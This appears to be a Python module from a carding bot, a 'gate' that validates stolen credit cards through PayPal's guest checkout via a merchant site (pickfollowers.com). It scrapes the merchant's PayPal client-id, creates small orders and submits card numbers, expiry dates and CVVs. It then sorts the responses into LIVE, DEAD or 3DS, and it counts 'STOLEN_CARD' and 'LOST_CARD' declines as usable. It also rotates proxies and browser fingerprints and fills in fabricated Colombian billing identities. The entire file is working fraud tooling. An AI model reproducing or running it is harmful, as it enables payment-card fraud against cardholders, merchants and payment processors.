"""
Gate PayPal Guest Card — CHK PIRATAS
Sitio: pickfollowers.com
Comando: /in | .in

Flujo:
  1. GET  pickfollowers.com/buy-instagram-followers/ → extraer client-id PayPal del HTML
  2. POST api.paypal.com/v1/oauth2/token             → Bearer token (facilitatorAccessToken)
  3. POST paypal.com/v2/checkout/orders              → crear orden (~$2.49 USD) → order_id
  4. POST paypal.com/graphql?OnboardGuestMutation    → onboardGuest con datos de tarjeta
  5. Evaluar respuesta → LIVE / DEAD / 3DS / ERROR

Lógica de clasificación (OnboardGuestMutation):
  LIVE:  data.onboardAccount.buyer.auth.accessToken presente (sin errores)
  3DS:   flags.is3DSecureRequired=true  O  paymentContingencies.threeDomainSecure.status
  DEAD:  errors[].data.declinedInstruments[].reason_code en lista DEAD
         errors[].data.state == "NON_PAYABLE"
  LIVE:  errors[].data.declinedInstruments[].reason_code en lista LIVE
         (tarjeta existe, banco la frenó por motivo no fatal)
"""
import asyncio
import base64
import json
import re
import random
import uuid

import httpx

from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult

logger = get_logger("gates.paypal_in")

# ── Constantes ────────────────────────────────────────────────────────────────
PRODUCT_PAGE   = "https://www.pickfollowers.com/buy-instagram-followers/"
ORDER_AMOUNT   = "2.49"
ORDER_CURRENCY = "USD"

PP_CLIENT_ID_FALLBACK = "Adwgq7ZuiiDUy8AzBtgh2i8VCWUqAm3Ue8fQ6tQMrxk9G57vzj4lUKY6DrW-RLAgfbJMtF0hVORY1KSF"

PP_OAUTH_URL         = "https://api.paypal.com/v1/oauth2/token"
PP_ORDERS_URL        = "https://www.paypal.com/v2/checkout/orders"
PP_ONBOARD_GUEST_URL = "https://www.paypal.com/graphql?OnboardGuestMutation"

SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]

CO_BILLING = [
    {"first": "JUAN DAVID", "last": "MARTINEZ MEDINA", "state": "MAGDALENA",    "city": "SANTA MARTA",  "postcode": "470006",
     "address": "Cl. 50 #66-19, Santa Marta, Magdalena, Colombia Torre B #302",  "phone": "3170566819"},
    {"first": "CARLOS",     "last": "RODRIGUEZ PEREZ", "state": "CUNDINAMARCA", "city": "BOGOTA",        "postcode": "110111",
     "address": "Cra. 15 #93-47, Bogota, Cundinamarca, Colombia",                "phone": "3001234567"},
    {"first": "ANDREA",     "last": "LOPEZ GARCIA",    "state": "ANTIOQUIA",    "city": "MEDELLIN",      "postcode": "050021",
     "address": "Av. El Poblado #1-40, Medellin, Antioquia, Colombia",           "phone": "3209876543"},
    {"first": "MARIA",      "last": "GONZALEZ SILVA",  "state": "VALLE",        "city": "CALI",          "postcode": "760041",
     "address": "Calle 5 #38-40, Cali, Valle del Cauca, Colombia",               "phone": "3154567890"},
    {"first": "PEDRO",      "last": "VARGAS MONTOYA",  "state": "ATLANTICO",    "city": "BARRANQUILLA",  "postcode": "080001",
     "address": "Cra. 43 #12-20, Barranquilla, Atlantico, Colombia",             "phone": "3112345678"},
    {"first": "SOFIA",      "last": "HERRERA SUAREZ",  "state": "SANTANDER",    "city": "BUCARAMANGA",   "postcode": "680001",
     "address": "Calle 35 #12-60, Bucaramanga, Santander, Colombia",             "phone": "3178889900"},
]

ONBOARD_GUEST_MUTATION = """mutation OnboardGuestMutation($bank: BankAccountInput, $billingAddress: AddressInput, $card: CardInput, $country: CountryCodes, $currencyConversionType: CheckoutCurrencyConversionType, $dateOfBirth: DateOfBirth, $email: String, $firstName: String!, $lastName: String!, $phone: PhoneInput, $shareAddressWithDonatee: Boolean, $shippingAddress: AddressInput, $supportedThreeDsExperiences: [ThreeDSPaymentExperience], $token: String!) {
  onboardAccount: onboardGuest(
    bank: $bank
    billingAddress: $billingAddress
    card: $card
    country: $country
    currencyConversionType: $currencyConversionType
    dateOfBirth: $dateOfBirth
    email: $email
    firstName: $firstName
    lastName: $lastName
    phone: $phone
    shareAddressWithDonatee: $shareAddressWithDonatee
    shippingAddress: $shippingAddress
    token: $token
  ) {
    buyer {
      auth {
        accessToken
        __typename
      }
      userId
      __typename
    }
    flags {
      is3DSecureRequired
      __typename
    }
    ...fundingOptions
    paymentContingencies {
      threeDomainSecure(experiences: $supportedThreeDsExperiences) {
        status
        redirectUrl {
          href
          __typename
        }
        method
        parameter
        experience
        requestParams {
          key
          value
          __typename
        }
        __typename
      }
      ...threeDSContingencyData
      __typename
    }
    __typename
  }
}

fragment fundingOptions on CheckoutSession {
  fundingOptions {
    allPlans {
      fundingSources {
        fundingInstrument {
          id
          __typename
        }
        amount {
          currencyCode
          currencyValue
          __typename
        }
        __typename
      }
      __typename
    }
    fundingInstrument {
      id
      lastDigits
      name
      nameDescription
      type
      __typename
    }
    __typename
  }
  __typename
}

fragment threeDSContingencyData on PaymentContingencies {
  threeDSContingencyData {
    name
    causeName
    resolution {
      type
      resolutionName
      paymentCard {
        billingAddress {
          line1
          line2
          city
          state
          country
          postalCode
          __typename
        }
        expireYear
        expireMonth
        currencyCode
        cardProductClass
        id
        encryptedNumber
        type
        number
        bankIdentificationNumber
        __typename
      }
      contingencyContext {
        deviceDataCollectionUrl {
          href
          __typename
        }
        jwtSpecification {
          jwtDuration
          jwtIssuer
          jwtOrgUnitId
          type
          __typename
        }
        authenticationProvider
        cardBrandProcessed
        reason
        referenceId
        source
        __typename
      }
      __typename
    }
    __typename
  }
  __typename
}
"""


# ── Helpers ───────────────────────────────────────────────────────────────────

def _gen_session_id() -> str:
    return "uid_" + uuid.uuid4().hex[:16]


def _extract_pp_client_id(html: str) -> str | None:
    m = re.search(r'paypal\.com/sdk/js\?[^"\']*client-id=([A-Za-z0-9_\-]+)', html)
    if m:
        return m.group(1)
    m = re.search(r'data-client-id=["\']([A-Za-z0-9_\-]+)["\']', html)
    if m:
        return m.group(1)
    for enc in re.findall(r'sdkMeta=([A-Za-z0-9+/=]+)', html):
        try:
            decoded = base64.b64decode(enc + "==").decode("utf-8", errors="ignore")
            m = re.search(r'client-id=([A-Za-z0-9_\-]+)', decoded)
            if m:
                return m.group(1)
        except Exception:
            pass
    return None


def _card_type(cc: str) -> str:
    if cc.startswith("4"):
        return "VISA"
    if cc[:2] in ("51","52","53","54","55") or (len(cc) >= 4 and 2221 <= int(cc[:4]) <= 2720):
        return "MASTER_CARD"
    if cc[:2] in ("34","37"):
        return "AMEX"
    if cc.startswith("6011") or cc.startswith("65"):
        return "DISCOVER"
    return "VISA"


def _proxy_url() -> str | None:
    from app.services.proxy_manager import proxy_manager
    if not proxy_manager.is_loaded:
        return None
    p = proxy_manager.get_proxy()
    return p.url if p else None


def _parse_onboard_guest_response(data: dict) -> tuple[str, str]:
    """
    Parsea la respuesta de OnboardGuestMutation.

    Caso LIVE (sin errors):
      data.onboardAccount.buyer.auth.accessToken → presente

    Caso con errors:
      errors[0].data.declinedInstruments[0]:
        reason_code  → clave principal LIVE/DEAD
        decline_type → contexto adicional
      errors[0].data.fundingOptions.disallowedInstruments[0].declineReason
      errors[0].data.state → "NON_PAYABLE" = DEAD
      errors[0].message    → texto del error ("NEED_CREDIT_CARD", etc.)
    """
    errors = data.get("errors", [])
    result = (data.get("data") or {}).get("onboardAccount")

    # ── Sin errores → verificar 3DS o LIVE ────────────────────────────────
    if result and not errors:
        flags         = result.get("flags") or {}
        contingencies = result.get("paymentContingencies") or {}
        tds           = contingencies.get("threeDomainSecure") or {}

        if flags.get("is3DSecureRequired") or (tds.get("status") and tds["status"] != "NOT_REQUIRED"):
            return "3DS", f"3D Secure requerido — {tds.get('status', 'challenge')}"

        buyer = result.get("buyer") or {}
        auth  = buyer.get("auth") or {}
        if auth.get("accessToken"):
            return "LIVE", "Aprobada — buyer autenticado"

        return "LIVE", "Aprobada"

    if not errors:
        return "ERROR", "Respuesta vacía sin errores ni data"

    err      = errors[0]
    msg      = err.get("message", "")
    err_data = err.get("data") or {}

    # ── declinedInstruments → fuente más fiable ───────────────────────────
    declined = err_data.get("declinedInstruments") or []
    if declined:
        di           = declined[0]
        reason_code  = di.get("reason_code", "").upper()
        decline_type = di.get("decline_type", "").upper()

        LIVE_CODES = {
            "INSUFFICIENT_FUNDS",
            "CARD_VELOCITY_EXCEEDED",
            "WITHDRAWAL_COUNT_LIMIT_EXCEEDED",
            "TRANSACTION_NOT_ALLOWED",
            "ACTIVITY_LIMIT_EXCEEDED",
            "RESTRICTED_CARD",
            "LOST_CARD",
            "STOLEN_CARD",
            "PICKUP_CARD",
            "INCORRECT_CVC",
            "SECURITY_CODE_INCORRECT",
        }
        DEAD_CODES = {
            "CARD_VERIFICATION_FAILED",
            "INVALID_CARD_NUMBER",
            "INVALID_ACCOUNT",
            "CARD_EXPIRED",
            "INVALID_EXPIRY_DATE",
            "DO_NOT_TRY_AGAIN",
            "CARD_NOT_ACTIVE",
            "AVS_MISMATCH",
            "PROCESSOR_DECLINE",
        }

        if reason_code in LIVE_CODES:
            return "LIVE", f"{reason_code}" + (f" — {decline_type}" if decline_type else "")
        if reason_code in DEAD_CODES:
            return "DEAD", f"{reason_code}" + (f" — {decline_type}" if decline_type else "")
        # Tiene decline_type definido pero reason_code desconocido → DEAD
        if decline_type and decline_type not in ("UNKNOWN", ""):
            return "DEAD", f"{reason_code or decline_type}"

    # ── disallowedInstruments ─────────────────────────────────────────────
    funding_opts = err_data.get("fundingOptions") or {}
    disallowed   = funding_opts.get("disallowedInstruments") or []
    if disallowed:
        reason = disallowed[0].get("declineReason", "")
        if reason:
            return "DEAD", f"unsupported: {reason}"

    # ── state NON_PAYABLE ─────────────────────────────────────────────────
    if err_data.get("state") == "NON_PAYABLE":
        return "DEAD", f"NON_PAYABLE — {msg}"

    # ── message text fallback ─────────────────────────────────────────────
    lower = msg.lower()

    if any(x in lower for x in ["3d", "3ds", "authentication_required"]):
        return "3DS", f"3D Secure — {msg}"

    for sig in ["insufficient_funds", "velocity",
                "transaction_not_allowed", "restricted", "pickup"]:
        if sig in lower:
            return "LIVE", msg

    for sig in ["need_credit_card", "card_verification_failed",
                "invalid_card", "invalid_account", "expired",
                "do_not_try_again", "processor_decline"]:
        if sig in lower:
            return "DEAD", msg

    if err.get("contingency"):
        return "DEAD", msg or "Contingency sin clasificar"

    return "ERROR", msg or "Error desconocido"


# ── Función async principal ───────────────────────────────────────────────────

async def _async_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "PayPal Guest"
    ua        = random.choice(USER_AGENTS)
    billing   = random.choice(CO_BILLING)
    proxy     = _proxy_url()

    year_4 = year if len(year) == 4 else f"20{year}"
    expiry = f"{month.zfill(2)}/{year_4}"
    email  = f"{billing['first'].split()[0].lower()}{random.randint(100, 9999)}@gmail.com"
    session_id     = _gen_session_id()
    btn_session_id = _gen_session_id()
    card_type      = _card_type(cc)

    try:
        async with httpx.AsyncClient(
            follow_redirects=True,
            timeout=httpx.Timeout(30.0, connect=10.0),
            proxy=proxy,
            transport=httpx.AsyncHTTPTransport(retries=1),
        ) as client:

            # ── PASO 1: GET producto → client-id dinámico ─────────────────────
            logger.debug("[PayPalIN] Paso 1: GET product page → client-id")
            r1 = await client.get(
                PRODUCT_PAGE,
                headers={
                    "accept": "text/html,application/xhtml+xml,*/*;q=0.8",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
                    "sec-ch-ua-platform": '"Windows"',
                    "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
                    "sec-fetch-site": "none", "upgrade-insecure-requests": "1",
                    "user-agent": ua,
                },
            )
            pp_client_id = _extract_pp_client_id(r1.text) or PP_CLIENT_ID_FALLBACK
            logger.debug(f"[PayPalIN] Client-ID: {pp_client_id[:24]}...")

            # ── PASO 2: Bearer token ──────────────────────────────────────────
            logger.debug("[PayPalIN] Paso 2: Bearer token")
            basic_creds = base64.b64encode(f"{pp_client_id}:".encode()).decode()

            r2 = await client.post(
                PP_OAUTH_URL,
                headers={
                    "accept": "application/json",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "authorization": f"Basic {basic_creds}",
                    "content-type": "application/x-www-form-urlencoded",
                    "origin": "https://www.paypal.com",
                    "referer": "https://www.paypal.com/",
                    "user-agent": ua,
                },
                content="grant_type=client_credentials",
            )

            try:
                bearer_token = r2.json().get("access_token")
            except Exception:
                bearer_token = None

            if not bearer_token:
                return CheckResult(
                    status="ERROR",
                    message=f"No se pudo obtener Bearer token. HTTP {r2.status_code}",
                    gate_name=gate_name, response_raw=r2.text[:300], cc_bin=cc[:6],
                )

            # ── PASO 3: Crear orden $2.49 ─────────────────────────────────────
            logger.debug("[PayPalIN] Paso 3: Crear orden")
            r3 = await client.post(
                PP_ORDERS_URL,
                headers={
                    "accept": "application/json",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "authorization": f"Bearer {bearer_token}",
                    "content-type": "application/json",
                    "origin": "https://www.paypal.com",
                    "prefer": "return=representation",
                    "referer": "https://www.paypal.com/",
                    "paypal-partner-attribution-id": "",
                    "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
                    "sec-ch-ua-platform": '"Windows"',
                    "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin", "user-agent": ua,
                },
                json={
                    "purchase_units": [
                        {"amount": {"value": ORDER_AMOUNT, "currency_code": ORDER_CURRENCY}}
                    ],
                    "intent": "CAPTURE",
                    "application_context": {},
                },
            )

            try:
                order_id = r3.json().get("id")
            except Exception:
                order_id = None

            if not order_id:
                return CheckResult(
                    status="ERROR",
                    message=f"No se pudo crear orden PayPal. HTTP {r3.status_code}",
                    gate_name=gate_name, response_raw=r3.text[:300], cc_bin=cc[:6],
                )
            logger.debug(f"[PayPalIN] Order ID: {order_id}")

            # ── PASO 4: OnboardGuestMutation ──────────────────────────────────
            logger.debug("[PayPalIN] Paso 4: OnboardGuestMutation")
            checkout_referer = (
                f"https://www.paypal.com/checkoutnow?token={order_id}"
                f"&sessionID={session_id}&buttonSessionID={btn_session_id}"
                f"&fundingSource=card&buyerCountry=CO&locale.x=es_MX"
                f"&commit=true&clientID={pp_client_id}&env=production"
                f"&country.x=CO&xcomponent=1"
            )

            r4 = await client.post(
                PP_ONBOARD_GUEST_URL,
                headers={
                    "accept": "*/*",
                    "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
                    "content-type": "application/json",
                    "origin": "https://www.paypal.com",
                    "paypal-client-context": order_id,
                    "paypal-client-metadata-id": session_id,
                    "referer": checkout_referer,
                    "sec-ch-ua": SEC_CH_UA, "sec-ch-ua-mobile": "?0",
                    "sec-ch-ua-platform": '"Windows"',
                    "sec-fetch-dest": "empty", "sec-fetch-mode": "cors",
                    "sec-fetch-site": "same-origin",
                    "sec-fetch-storage-access": "active",
                    "user-agent": ua,
                    "x-app-name": "checkoutuinodeweb_weasley",
                    "x-country": "CO",
                    "x-locale": "es_CO",
                    "x-requested-with": "fetch",
                },
                json={
                    "operationName": "OnboardGuestMutation",
                    "variables": {
                        "card": {
                            "cardNumber":     cc,
                            "expirationDate": expiry,
                            "securityCode":   cvv,
                            "type":           card_type,
                        },
                        "currencyConversionType": "PAYPAL",
                        "country":    "CO",
                        "email":      email,
                        "firstName":  billing["first"],
                        "lastName":   billing["last"],
                        "phone": {
                            "countryCode": "57",
                            "number":      billing["phone"],
                            "type":        "MOBILE",
                        },
                        "supportedThreeDsExperiences": ["IFRAME"],
                        "token": order_id,
                        "billingAddress": {
                            "line1":      billing["address"],
                            "line2":      billing["address"],
                            "city":       billing["city"],
                            "postalCode": billing["postcode"],
                            "state":      billing["state"],
                            "accountQuality": {
                                "autoCompleteType":             "MERCHANT_PREFILLED",
                                "isUserModified":               True,
                                "twoFactorPhoneVerificationId": "",
                            },
                            "country":    "CO",
                            "familyName": billing["last"],
                            "givenName":  billing["first"],
                        },
                        "shippingAddress": {
                            "line1":      billing["address"],
                            "line2":      billing["address"],
                            "city":       billing["city"],
                            "postalCode": billing["postcode"],
                            "state":      billing["state"],
                            "accountQuality": {
                                "autoCompleteType":             "MERCHANT_PREFILLED",
                                "isUserModified":               True,
                                "twoFactorPhoneVerificationId": "",
                            },
                            "country":    "CO",
                            "familyName": billing["last"],
                            "givenName":  billing["first"],
                        },
                        "crsData": None,
                    },
                    "query": ONBOARD_GUEST_MUTATION,
                },
            )

            try:
                gql_data = r4.json()
            except Exception:
                return CheckResult(
                    status="ERROR", message="Respuesta GraphQL no parseable.",
                    gate_name=gate_name, response_raw=r4.text[:300], cc_bin=cc[:6],
                )

            status, message = _parse_onboard_guest_response(gql_data)
            return CheckResult(
                status=status, message=message,
                gate_name=gate_name,
                response_raw=json.dumps(gql_data)[:500],
                cc_bin=cc[:6],
            )

    except httpx.TimeoutException:
        return CheckResult(status="ERROR", message="Connection timeout.",
                           gate_name=gate_name, response_raw="Timeout", cc_bin=cc[:6])
    except httpx.RequestError as e:
        return CheckResult(status="ERROR", message=f"Network error: {str(e)[:100]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])
    except Exception as e:
        logger.exception(f"[PayPalIN] Unexpected error: {e}")
        return CheckResult(status="ERROR", message=f"{type(e).__name__}: {str(e)[:80]}",
                           gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])


# ── Clase del gate ────────────────────────────────────────────────────────────

class PayPalINGate(BaseGate):
    @property
    def name(self) -> str:
        return "PayPal Guest"

    @property
    def command(self) -> str:
        return "in"

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await _async_check(cc, month, year, cvv)
